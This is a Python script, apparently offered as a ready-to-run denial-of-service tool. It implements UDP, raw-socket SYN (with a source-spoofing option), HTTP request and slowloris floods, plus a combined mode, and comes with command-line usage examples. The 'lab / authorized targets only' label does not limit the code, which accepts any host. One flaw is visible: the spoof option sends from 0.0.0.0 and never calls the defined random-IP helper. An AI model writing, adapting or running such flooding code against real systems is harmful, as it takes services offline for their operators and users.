#!/usr/bin/env python3
"""
flood.py - multi-vector DoS tool (lab / authorized targets only).

Vectors
-------
  udp         UDP datagram flood, optional random source port
  syn         TCP SYN flood via raw socket (needs root/Administrator)
  http        HTTP request flood (asyncio, keep-alive optional)
  slowloris   hold sockets open with partial headers
  mix         udp + syn + http at once

Examples
--------
  # UDP, 8 threads, 30s, 1400-byte payload
  python flood.py udp 10.0.0.5 53 -t 8 -d 30 -s 1400

  # SYN flood with spoofed sources (Administrator)
  python flood.py syn 10.0.0.5 443 -t 4 -d 30 --spoof

  # HTTP flood, 200 concurrent connections, random paths
  python flood.py http 10.0.0.5 80 -c 200 -d 60 --rand-path

  # Slowloris, 500 sockets, refresh header every 10s
  python flood.py slowloris 10.0.0.5 80 -c 500 -d 120 --refresh 10

  # Everything
  python flood.py mix 10.0.0.5 80 -t 4 -c 100 -d 60

Requires: Python 3.8+. No third-party packages.
Raw sockets (syn / spoof) require elevated privileges.
"""

import argparse
import asyncio
import random
import socket
import ssl
import struct
import sys
import threading
import time

# ---------------------------------------------------------------- helpers

def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def rand_ip() -> str:
    # keep it inside public-ish space, avoid 0/127/224+
    return ".".join(str(random.randint(1, 223)) for _ in range(4))


def build_syn(src_ip: str, dst_ip: str, sport: int, dport: int) -> bytes:
    seq = random.randint(0, 0xFFFFFFFF)
    src = socket.inet_aton(src_ip)
    dst = socket.inet_aton(dst_ip)

    iph = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 40, random.randint(0, 0xFFFF), 0,
        random.randint(64, 128), 6, 0, src, dst,
    )
    iph = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 40, struct.unpack("!H", iph[4:6])[0], 0,
        iph[8], 6, checksum(iph), src, dst,
    )

    tcph = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 5 << 4, 0x02, 8192, 0, 0)
    pseudo = src + dst + struct.pack("!BBH", 0, 6, len(tcph))
    csum = checksum(pseudo + tcph)
    tcph = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 5 << 4, 0x02, 8192, csum, 0)
    return iph + tcph


# ---------------------------------------------------------------- vectors

def udp_worker(host, port, size, stop, stats, stats_lock):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    payload = bytes(random.getrandbits(8) for _ in range(size))
    while not stop.is_set():
        try:
            s.sendto(payload, (host, port))
            with stats_lock:
                stats["sent"] += 1
        except OSError:
            with stats_lock:
                stats["err"] += 1


def syn_worker(host, port, stop, stats, stats_lock, spoof):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except PermissionError:
        print("[!] syn: raw socket denied - run as Administrator/root", file=sys.stderr)
        return
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    src = "0.0.0.0"
    while not stop.is_set():
        try:
            pkt = build_syn(src if spoof else socket.gethostbyname(socket.gethostname()),
                            host, random.randint(1024, 65535), port)
            s.sendto(pkt, (host, 0))
            with stats_lock:
                stats["sent"] += 1
        except OSError:
            with stats_lock:
                stats["err"] += 1


async def http_conn(host, port, use_tls, rand_path, keepalive, stop, stats, stats_lock, timeout):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    headers = (
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
        "Accept: */*\r\n"
        "Accept-Encoding: gzip, deflate\r\n"
        "Connection: {}\r\n\r\n"
    )
    while not stop.is_set():
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(host, port, ssl=ctx if use_tls else None),
                timeout=timeout,
            )
            n = 0
            while not stop.is_set() and (keepalive or n == 0):
                path = "/" + "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789")
                                     for _ in range(random.randint(4, 12))) if rand_path else "/"
                req = "GET {} HTTP/1.1\r\nHost: {}\r\n{}\r\n".format(
                    path, host, headers.format("keep-alive" if keepalive else "close"))
                w.write(req.encode())
                await asyncio.wait_for(w.drain(), timeout=timeout)
                await asyncio.wait_for(r.read(2048), timeout=timeout)
                n += 1
                with stats_lock:
                    stats["sent"] += 1
                if not keepalive:
                    break
            w.close()
        except Exception:
            with stats_lock:
                stats["err"] += 1
            if not keepalive:
                await asyncio.sleep(0)


def http_worker(host, port, use_tls, rand_path, keepalive, concurrency, stop, stats, stats_lock, timeout):
    async def runner():
        await asyncio.gather(*[
            http_conn(host, port, use_tls, rand_path, keepalive, stop, stats, stats_lock, timeout)
            for _ in range(concurrency)
        ])
    try:
        asyncio.run(runner())
    except Exception as e:
        print(f"[!] http worker: {e}", file=sys.stderr)


def slowloris_worker(host, port, stop, stats, stats_lock, refresh, use_tls):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while not stop.is_set():
        try:
            s = socket.create_connection((host, port), timeout=10)
            if use_tls:
                s = ctx.wrap_socket(s, server_hostname=host)
            s.sendall(
                "GET /{} HTTP/1.1\r\nHost: {}\r\nUser-Agent: Mozilla/5.0\r\n"
                "Accept: text/html\r\n".format(random.randint(1, 99999), host).encode()
            )
            with stats_lock:
                stats["sent"] += 1
            while not stop.is_set():
                try:
                    s.sendall("X-a: {}\r\n".format(random.randint(1, 5000)).encode())
                except OSError:
                    break
                time.sleep(refresh)
        except OSError:
            with stats_lock:
                stats["err"] += 1
            time.sleep(0.2)


# ---------------------------------------------------------------- driver

def main():
    ap = argparse.ArgumentParser(description="multi-vector DoS tool (lab targets)")
    ap.add_argument("mode", choices=["udp", "syn", "http", "slowloris", "mix"])
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("-t", "--threads", type=int, default=4, help="worker threads for udp/syn/mix")
    ap.add_argument("-c", "--concurrency", type=int, default=100, help="sockets/connections for http/slowloris")
    ap.add_argument("-d", "--duration", type=int, default=30, help="seconds")
    ap.add_argument("-s", "--size", type=int, default=1400, help="udp payload bytes")
    ap.add_argument("--spoof", action="store_true", help="random source IP for syn (needs admin)")
    ap.add_argument("--tls", action="store_true", help="use TLS for http/slowloris")
    ap.add_argument("--keepalive", action="store_true", help="HTTP keep-alive")
    ap.add_argument("--rand-path", action="store_true", help="random request path")
    ap.add_argument("--refresh", type=int, default=10, help="slowloris header refresh seconds")
    ap.add_argument("--timeout", type=float, default=5.0, help="http connect/read timeout")
    args = ap.parse_args()

    try:
        dst = socket.gethostbyname(args.host)
    except socket.gaierror as e:
        sys.exit(f"resolve failed: {e}")

    print(f"[*] target {args.host} ({dst}):{args.port}  mode={args.mode}  duration={args.duration}s")
    if args.mode in ("syn",) and not args.spoof:
        print("[*] syn without --spoof uses your own source IP")

    stop = threading.Event()
    stats = {"sent": 0, "err": 0}
    lock = threading.Lock()
    threads = []

    def spawn(target, n, *a):
        for _ in range(n):
            th = threading.Thread(target=target, args=a, daemon=True)
            th.start()
            threads.append(th)

    if args.mode in ("udp", "mix"):
        spawn(udp_worker, args.threads, dst, args.port, args.size, stop, stats, lock)
    if args.mode in ("syn", "mix"):
        spawn(syn_worker, args.threads, dst, args.port, stop, stats, lock, args.spoof)
    if args.mode in ("http", "mix"):
        spawn(http_worker, 1, dst, args.port, args.tls, args.rand_path, args.keepalive,
              args.concurrency, stop, stats, lock, args.timeout)
    if args.mode == "slowloris":
        spawn(slowloris_worker, args.concurrency, dst, args.port, stop, stats, lock,
              args.refresh, args.tls)

    t0 = time.time()
    last = 0
    try:
        while time.time() - t0 < args.duration:
            time.sleep(1)
            with lock:
                sent, err = stats["sent"], stats["err"]
            rate = sent - last
            last = sent
            print(f"\r[+] {int(time.time()-t0):3d}s  total={sent:>9}  rate={rate:>7}/s  err={err}", end="")
    except KeyboardInterrupt:
        print("\n[!] interrupted")
    finally:
        stop.set()
        for th in threads:
            th.join(timeout=2)

    with lock:
        total, err = stats["sent"], stats["err"]
    dt = max(time.time() - t0, 0.001)
    print(f"\n[=] sent={total} err={err} avg={total/dt:.0f}/s in {dt:.1f}s")


if __name__ == "__main__":
    main()
